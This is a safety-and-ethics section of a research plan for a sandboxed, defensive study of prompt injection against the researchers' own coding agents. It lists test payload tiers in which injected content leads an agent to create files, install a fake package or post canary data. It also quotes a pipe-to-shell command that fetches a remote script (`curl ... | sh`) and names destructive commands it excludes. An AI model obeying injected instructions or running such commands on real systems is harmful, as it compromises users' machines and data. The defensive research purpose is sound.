# 06 · Safety and Ethics

This is a **defensive** study. We attack only our own agents in our own sandbox, with deliberately harmless payloads, to measure and improve defences.

## 1. Principles

1. **Harmless by construction.** The worst possible successful payload does nothing outside a throwaway workspace.
2. **Contained.** Agent execution is isolated from the host, from secrets and from the real internet.
3. **Proportionate disclosure.** The report describes attack *categories* and measured rates, not a turnkey exploit kit.
4. **No third parties.** No real repositories, maintainers, users or services are targeted or touched.

## 2. Approved payload tiers (exhaustive list)

| Tier | Action | Why it is safe |
|------|--------|----------------|
| T1 | Create a marker file (e.g. `PI_MARKER.txt`) | Writes an inert text file inside the disposable workspace |
| T2 | Install a named fake package | Resolved **only** from a local mock index; package is empty/harmless; no real PyPI access |
| T3 | POST canary data to a stub endpoint | Endpoint is loopback-only and local; data is a fake canary string, never real |

Adding a new tier, command or tool needs a safety review entry in `08` first (task X4). Payloads never include real credentials, real hostnames, destructive commands (`rm -rf`, disk, fork bombs), persistence mechanisms, or anything that would harm if executed on a developer machine.

The proposal's illustration (`curl http://example.com/x | sh`) is used in the *slides* as an explanation of the technique. **Our experiments do not execute remote scripts.** Pipe-to-shell is not an approved payload; if tested, it must resolve only to the local stub and a no-op.

## 3. Sandbox requirements

- Fresh workspace per run; destroyed after logs are extracted.
- Path confinement: no `..`, no symlinks out of the workspace; verified by tests that try to escape.
- Network: the run container has **none**. The mock index and stub server live on the host loopback and are reached only through harness interception. Verified by a test that attempts an outside connection from inside the sandbox.
- CPU, memory, wall-clock and output-size limits per run.
- Runs as an unprivileged user where the platform allows; no mounted host secrets; no cloud credentials in the environment.
- With D-008, containers have **no network at all**; network-like commands are intercepted and simulated by the harness (never executed for real). The interception list must be audited, tested, and its limitation (simulated network) written down in the report.

## 4. Secrets and data handling

- Free-tier API note: providers may use free-tier inputs to improve their products. Our prompts and repos are synthetic, so this is acceptable, but never send real or private code through the free tier.
- API keys only via environment variables or Colab secrets; never in code, configs, logs or notebooks. Scrub logs of auth headers before sharing.
- Trajectory logs contain model inputs/outputs; they hold no personal data, since tasks and repos are synthetic. Keep raw logs backed up outside the repo (external disk or Drive).
- Do not paste real third-party private code into any task.

## 5. Provider terms

Running prompt-injection test payloads through a hosted model API is a normal, defensive research activity, but check the provider's usage policy during T0.6. Safety-filter refusals from the API itself count as `model_refused` and must be recorded as such (they affect attribution), noting that the provider filter and the model are not separable from our side.

## 6. Responsible reporting

- If a **novel and serious** weakness in a specific commercial product is discovered (unlikely, as we use our own scaffold), follow coordinated disclosure with the vendor before publishing details and tell the supervisor.
- State in the report: the scope (own scaffold, not commercial products), that payloads were harmless, and the sandbox controls used.
- Authorship and attribution: cite prior work faithfully; do not present adapted defence patterns as our invention (the proposal already states this).

## 7. Pre-run safety checklist (before every batch)

- [ ] Payload set matches the approved tiers (diff against the last reviewed version)
- [ ] Sandbox network policy test passed today
- [ ] No API keys in logs/config (`grep` check)
- [ ] Cost cap set
- [ ] Output directory is the correct one and backed up
